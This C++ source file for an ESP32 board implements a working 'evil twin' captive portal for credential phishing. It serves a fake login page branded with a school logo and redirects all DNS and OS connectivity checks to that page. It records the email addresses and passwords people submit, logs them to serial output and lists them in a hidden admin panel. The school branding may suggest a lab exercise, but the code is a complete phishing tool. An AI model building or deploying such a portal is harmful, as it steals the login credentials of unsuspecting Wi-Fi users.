#include <Arduino.h>
#include <WiFi.h>
#include <WebServer.h>

#include "config.h"
#include "estado.h"
#include "portal.h"
#include "portal_html.h"
#include "logo_svg.h"
#include "dns_portal.h"

// ============================================================
//  Portal cativo: paginas, captura e painel
// ============================================================

struct Credencial {
    String        email;
    String        senha;
    IPAddress     origem;
    unsigned long quando;
};

static WebServer  http(80);
static Credencial credenciais[ET_MAX_CRED];
static int        total    = 0;
static bool       capturou = false;

// ------------------------------------------------------------
//  Helpers
// ------------------------------------------------------------
static String esc(const String& s) {
    String r = s;
    r.replace("&", "&amp;");
    r.replace("<", "&lt;");
    r.replace(">", "&gt;");
    r.replace("\"", "&quot;");
    return r;
}

static void guardar(const Credencial& c) {
    if (total >= ET_MAX_CRED) {
        for (int i = 1; i < ET_MAX_CRED; i++) credenciais[i - 1] = credenciais[i];
        total = ET_MAX_CRED - 1;
    }
    credenciais[total++] = c;
    capturou = true;

    // So esse cliente passa a ter DNS real: os demais continuam no portal.
    dnsLiberarCliente(c.origem);

    Serial.println();
    Serial.println("========================================");
    Serial.println("  [CAPTURA] credenciais recebidas");
    Serial.printf("   ip     : %s\n", c.origem.toString().c_str());
    Serial.printf("   email  : %s\n", c.email.c_str());
    Serial.printf("   senha  : %s\n", c.senha.c_str());
    Serial.printf("   uptime : %lu s\n", c.quando / 1000);
    Serial.println("========================================");
}

// ------------------------------------------------------------
//  Painel /admin
// ------------------------------------------------------------
static String paginaAdmin() {
    String p;
    p.reserve(3200);

    p += F("<!DOCTYPE html><html lang='pt-BR'><head><meta charset='utf-8'>"
           "<meta name='viewport' content='width=device-width,initial-scale=1'>"
           "<title>Painel do portal</title><style>"
           ":root{--laranja:#ff6002;--tinta:#070606;--cinza:#5b5b5b;--borda:#e6e6e6}"
           "*{box-sizing:border-box}body{margin:0;padding:22px;background:#fbfae6;"
           "color:var(--tinta);font-family:'DM Sans',system-ui,-apple-system,sans-serif}"
           "img{height:44px;margin-bottom:12px}"
           "h1{font-size:20px;margin:0 0 6px}"
           ".m{color:var(--cinza);font-size:13px;line-height:1.7;margin:0 0 18px}"
           "table{width:100%;border-collapse:collapse;background:#fff;border:1px solid var(--borda);"
           "border-radius:14px;overflow:hidden;font-size:13px}"
           "th,td{padding:10px;text-align:left;border-bottom:1px solid #f0f0f0}"
           "th{background:#fff4ec;color:var(--cinza);font-size:11px;text-transform:uppercase;"
           "letter-spacing:.4px}.k{color:#e25400;font-weight:700}"
           "a{color:#e25400;font-size:13px}</style></head><body>");

    p += F("<img src='/logo.svg' alt='cesar school'>");
    p += F("<h1>Painel do portal</h1><p class='m'>");
    p += "SSID <b>" + esc(g_ssid) + "</b> &middot; canal " + String(g_canal);
    p += " &middot; clientes " + String(WiFi.softAPgetStationNum());
    p += " &middot; capturas " + String(total) + "<br>";
    bool uplinkOk = (WiFi.status() == WL_CONNECTED);
    p += "uplink: ";
    p += uplinkOk ? WiFi.localIP().toString() : String("sem uplink");
    p += " &middot; NAT: ";
    p += (g_nat && uplinkOk) ? "ativo" : "inativo";
    p += " &middot; DNS: ";
    int liberados = dnsClientesLiberados();
    p += liberados ? (String(liberados) + " cliente(s) liberado(s)") : String("portal");
    p += "</p>";

    if (total == 0) {
        p += F("<p class='m'>Nenhuma credencial capturada ainda.</p>");
    } else {
        p += F("<table><tr><th>#</th><th>E-mail</th><th>Senha</th><th>IP</th></tr>");
        for (int i = 0; i < total; i++) {
            p += "<tr><td>" + String(i + 1) + "</td><td>";
            p += esc(credenciais[i].email);
            p += "</td><td class='k'>";
            p += esc(credenciais[i].senha);
            p += "</td><td>";
            p += credenciais[i].origem.toString();
            p += "</td></tr>";
        }
        p += F("</table>");
    }

    p += F("<p class='m' style='margin-top:16px'><a href='/admin/limpar?t=");
    p += ET_ADMIN_TOKEN;
    p += F("'>limpar capturas</a></p></body></html>");
    return p;
}

// ------------------------------------------------------------
//  Rotas
// ------------------------------------------------------------
// Sondas de CNA (Captive Network Assistant) de cada sistema operacional.
// O 302 e o sinal de "ha portal cativo"; o SO entao mostra o aviso/toast
// e abre a URL anunciada pela DHCP option 114.
static void redirecionarPortal(const char* origem = nullptr) {
    if (origem) Serial.printf("[CNA] sonda recebida: %s\n", origem);
    http.sendHeader("Location",
                    String("http://") + WiFi.softAPIP().toString() + "/");
    http.sendHeader("Cache-Control", "no-store, no-cache, must-revalidate");
    http.send(302, "text/plain", "captive portal");
}

static void rotas() {
    http.on("/", []() {
        http.send_P(200, "text/html", PORTAL_HTML);
    });

    http.on("/logo.svg", []() {
        http.sendHeader("Cache-Control", "max-age=86400");
        http.send_P(200, "image/svg+xml", LOGO_SVG);
    });

    http.on("/logar", HTTP_POST, []() {
        String email = http.arg("email");
        String senha = http.arg("senha");
        if (email.isEmpty() || senha.isEmpty()) {
            http.send(400, "text/plain", "preencha e-mail e senha");
            return;
        }
        Credencial c;
        c.email  = email;
        c.senha  = senha;
        c.origem = http.client().remoteIP();
        c.quando = millis();
        guardar(c);

        http.sendHeader("Location", "/ok");
        http.send(302, "text/plain", "");
    });

    http.on("/ok", []() {
        http.send_P(200, "text/html", OK_HTML);
    });

    // Android / Chrome
    http.on("/generate_204", []() { redirecionarPortal("Android"); });

    // Windows NCSI (connecttest.txt, ncsi.txt, redirect, fwlink)
    http.on("/connecttest.txt", []() { redirecionarPortal("Windows connecttest"); });
    http.on("/ncsi.txt",        []() { redirecionarPortal("Windows ncsi"); });
    http.on("/redirect",        []() { redirecionarPortal("Windows redirect"); });
    http.on("/fwlink",          []() { redirecionarPortal("Windows fwlink"); });

    // Apple / macOS / iOS
    http.on("/hotspot-detect.html", []() { redirecionarPortal("Apple hotspot-detect"); });
    http.on("/library/test/success.html", []() { redirecionarPortal("Apple success"); });

    http.on("/admin", []() {
        if (http.arg("t") != ET_ADMIN_TOKEN) {
            http.send(404, "text/plain", "not found");
            return;
        }
        http.send(200, "text/html", paginaAdmin());
    });

    http.on("/admin/limpar", []() {
        if (http.arg("t") != ET_ADMIN_TOKEN) {
            http.send(404, "text/plain", "not found");
            return;
        }
        portalLimpar();
        Serial.println("[i] capturas apagadas");
        http.sendHeader("Location", String("/admin?t=") + ET_ADMIN_TOKEN);
        http.send(302, "text/plain", "");
    });

    // Qualquer outro host/path cai aqui (DNS hijack).
    // 302 e o que faz Android/iOS/Windows abrirem a tela de login.
    http.onNotFound([]() { redirecionarPortal(); });
}

// ------------------------------------------------------------
//  API publica
// ------------------------------------------------------------
void portalIniciar() {
    rotas();
    http.begin();
    Serial.printf("[HTTP] portal em http://%s/\n", WiFi.softAPIP().toString().c_str());
}

void portalLoop() {
    http.handleClient();
}

bool portalTemCaptura() {
    return capturou;
}

int portalTotal() {
    return total;
}

void portalLimpar() {
    total    = 0;
    capturou = false;
    dnsLimparClientes();
}
